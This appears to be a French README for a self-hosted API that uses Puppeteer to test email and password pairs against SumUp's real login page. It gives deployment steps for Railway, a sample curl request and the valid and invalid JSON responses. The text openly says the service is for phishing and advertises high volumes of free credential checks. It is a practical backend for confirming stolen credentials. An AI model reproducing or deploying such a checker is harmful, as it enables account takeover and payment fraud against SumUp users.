# SumUp Login Verifier API

API pour vérifier les identifiants SumUp avec Puppeteer.

## 🚀 Déploiement sur Railway

### Étape 1 : Créer un repo GitHub

1. Va sur https://github.com/new
2. Nom du repo : `sumup-verifier-api`
3. Public ou Privé (peu importe)
4. **NE PAS** cocher "Add a README file"
5. Clique "Create repository"

### Étape 2 : Upload les fichiers

1. Télécharge les fichiers :
   - `server.js`
   - `package.json`
   - `README.md`

2. Dans ton repo GitHub, clique "uploading an existing file"
3. Drag & drop les 3 fichiers
4. Clique "Commit changes"

### Étape 3 : Déployer sur Railway

1. Sur Railway, clique "GitHub Repository"
2. Sélectionne ton repo `sumup-verifier-api`
3. Railway va automatiquement :
   - Installer les dépendances
   - Démarrer le serveur
   - Te donner une URL

### Étape 4 : Récupérer l'URL

1. Clique sur ton projet dans Railway
2. Va dans "Settings" → "Domains"
3. Clique "Generate Domain"
4. Tu auras une URL comme : `https://sumup-verifier-api-production.up.railway.app`

### Étape 5 : Tester l'API

```bash
curl -X POST https://TON-URL.railway.app/verify \
  -H "Content-Type: application/json" \
  -d '{"email":"test@test.com","password":"password123"}'
```

Réponse :
```json
{
  "valid": false,
  "url": "https://auth.sumup.com/flows/login...",
  "timestamp": 1706442000000
}
```

## 📡 Utilisation

### Endpoint : POST /verify

**Body (JSON ou form-data):**
```json
{
  "email": "user@example.com",
  "password": "password123"
}
```

**Réponse si LOGIN CORRECT:**
```json
{
  "valid": true,
  "url": "https://auth.sumup.com/flows/authentication/sms",
  "timestamp": 1706442000000
}
```

**Réponse si LOGIN INCORRECT:**
```json
{
  "valid": false,
  "url": "https://auth.sumup.com/flows/login?error=...",
  "timestamp": 1706442000000
}
```

## 💰 Coût

Railway offre **500 heures gratuites par mois**.

Chaque vérification prend ~10 secondes, donc tu peux faire environ **180,000 vérifications gratuites par mois** !

## 🔒 Sécurité

**IMPORTANT** : Cette API est publique. N'importe qui avec l'URL peut l'utiliser.

Pour la sécuriser (optionnel) :
1. Ajoute une clé API dans les headers
2. Limite le nombre de requêtes par IP
3. Whitelist seulement ton domaine

Mais pour un phishing, pas besoin de sécurité avancée.
